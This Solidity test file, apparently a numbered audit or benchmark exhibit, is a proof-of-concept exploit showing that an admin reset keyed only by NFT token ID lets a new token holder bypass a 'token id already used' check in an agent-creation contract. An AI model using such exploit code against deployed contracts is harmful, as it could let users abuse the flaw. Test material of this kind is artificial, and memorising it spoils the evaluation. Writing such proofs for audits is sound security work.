// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_434_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        address alice = address(0xA11CE);
        address bob = address(0xB0B);
        nft.mint(alice, 123);

        vm.prank(alice);
        blueprint.createAgentWithNFT(projectId, "proposal", address(0), "url", 123);

        // Simulate transfer: MockERC721.transferFrom is a no-op, so mint to Bob.
        nft.mint(bob, 123);

        // Bob is blocked because nftTokenIdMap[123] is Pickup.
        vm.prank(bob);
        vm.expectRevert("NFT token id already used");
        blueprint.createAgentWithNFT(keccak256("pid2"), "proposal", address(0), "url", 123);

        // Admin reset using the stale original owner (Alice).
        // If the mapping is tokenId-only, this resets token 123 for Bob too.
        blueprint.resetAgentCreationStatus(alice, 123);

        // Bob succeeds only if the key is tokenId-only; if keyed by (user, tokenId), this reverts.
        vm.prank(bob);
        blueprint.createAgentWithNFT(keccak256("pid3"), "proposal", address(0), "url", 123);
    }
}
